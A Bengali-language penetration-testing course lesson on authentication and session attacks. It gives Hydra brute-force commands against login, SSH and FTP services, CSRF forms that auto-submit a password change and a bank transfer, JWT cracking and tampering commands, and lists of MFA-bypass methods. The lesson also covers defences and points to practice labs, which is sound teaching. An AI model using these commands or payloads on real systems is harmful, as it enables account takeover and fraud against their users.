# ক্লাস ২০: Authentication ও Session Attacks 🔑

## 📌 এই ক্লাসে যা শিখবেন

- Authentication আক্রমণ (Brute Force, Credential Stuffing)
- Session Management আক্রমণ
- CSRF (Cross-Site Request Forgery)
- OAuth/SSO দুর্বলতা
- MFA Bypass

---

## ১. Brute Force ও Password Attacks

### Hydra দিয়ে Brute Force

```bash
# HTTP POST Login
hydra -l admin -P /usr/share/wordlists/rockyou.txt target.com http-post-form \
"/login:username=^USER^&password=^PASS^:Invalid credentials"

# SSH
hydra -l root -P wordlist.txt ssh://target.com

# FTP
hydra -L users.txt -P passwords.txt ftp://target.com

# বিভিন্ন অপশন
-l user     # একটি username
-L file     # Username list
-p pass     # একটি password
-P file     # Password list
-t 16       # থ্রেড সংখ্যা
-f           # প্রথম match এ থামুন
```

### Burp Suite Intruder দিয়ে

```
১. Login request ইন্টারসেপ্ট করুন
২. Send to Intruder
৩. password field সিলেক্ট করুন → Add §
৪. Payloads tab → Load wordlist
৫. Start attack
৬. Response length/status দেখে সফল login খুঁজুন
```

### Credential Stuffing

```
অন্য ওয়েবসাইট থেকে ফাঁস হওয়া username:password জোড়া ব্যবহার করে
আপনার টার্গেটে try করা।

রিসোর্স:
├── Have I Been Pwned (haveibeenpwned.com)
├── DeHashed
└── Breach databases
```

---

## ২. Session Attacks

### Session Fixation

```
আক্রমণকারী একটি known session ID ভিক্টিমকে দেয়।

১. আক্রমণকারী: http://target.com/?SID=KNOWN_SESSION_ID
২. ভিক্টিম এই link এ ক্লিক করে login করে
৩. আক্রমণকারী KNOWN_SESSION_ID ব্যবহার করে ভিক্টিমের সেশনে ঢোকে
```

### Session Hijacking

```
ভিক্টিমের active session cookie চুরি করা।

পদ্ধতি:
├── XSS → document.cookie চুরি
├── Network Sniffing → HTTP ট্রাফিক ক্যাপচার
├── MITM → SSL Stripping
└── Session Prediction → দুর্বল session ID অনুমান
```

---

## ৩. CSRF (Cross-Site Request Forgery)

```
ভিক্টিমের ব্রাউজার দিয়ে অনুমতি ছাড়া action করানো।

উদাহরণ: পাসওয়ার্ড পরিবর্তন
<form action="http://bank.com/change-password" method="POST">
  <input type="hidden" name="new_password" value="hacked123">
  <input type="submit" value="See cute kittens!">
</form>

অটো-submit:
<body onload="document.forms[0].submit()">
<form action="http://bank.com/transfer" method="POST">
  <input type="hidden" name="to" value="attacker">
  <input type="hidden" name="amount" value="10000">
</form>
</body>

প্রতিরোধ:
├── CSRF Token → প্রতিটি ফর্মে unique token
├── SameSite Cookie → SameSite=Strict
├── Referer/Origin header চেক
└── Re-authentication (গুরুত্বপূর্ণ action এ)
```

---

## ৪. OAuth ও JWT দুর্বলতা

### OAuth Misconfiguration

```
├── Open Redirect → redirect_uri manipulation
├── CSRF → state parameter missing
├── Token Leakage → Referer header এ token
└── Scope manipulation → low scope → high scope
```

### JWT Attacks

```bash
# alg: none attack
# Header: {"alg": "none"}
# Payload: {"user": "admin"}
# Signature: (empty)

# Key confusion (RS256 → HS256)
# Public key কে secret হিসেবে ব্যবহার

# Brute force secret
hashcat -m 16500 jwt.token wordlist.txt

# jwt_tool
python3 jwt_tool.py <JWT> -C -d wordlist.txt   # Crack
python3 jwt_tool.py <JWT> -T                     # Tamper
python3 jwt_tool.py <JWT> -X a                   # alg:none
```

---

## ৫. MFA Bypass

```
পদ্ধতি:
├── Response Manipulation → OTP validation response modify
├── Brute Force OTP → 4-6 digit OTP brute force
├── Token Reuse → ব্যবহৃত OTP আবার ব্যবহার
├── Backup Codes → Brute force backup codes
├── SIM Swapping → ফোন নম্বর হাইজ্যাক
├── OAuth bypass → MFA ছাড়া OAuth login
└── Race Condition → একসাথে অনেক request
```

---

## ৬. ল্যাব

```
১. DVWA → Brute Force, CSRF
২. PortSwigger → Authentication labs, CSRF labs
৩. Juice Shop → Login bypass challenges
```

---

## ✅ চেকলিস্ট

- [ ] Brute Force ও Credential Stuffing বুঝি
- [ ] Session hijacking ও fixation বুঝি
- [ ] CSRF আক্রমণ ও প্রতিরোধ জানি
- [ ] JWT attacks বুঝি
- [ ] MFA bypass techniques জানি

---

[⬅️ আগের ক্লাস](class-19.md) | [➡️ পরবর্তী ক্লাস: ক্লাস ২১ — File Upload ও Inclusion](class-21.md)
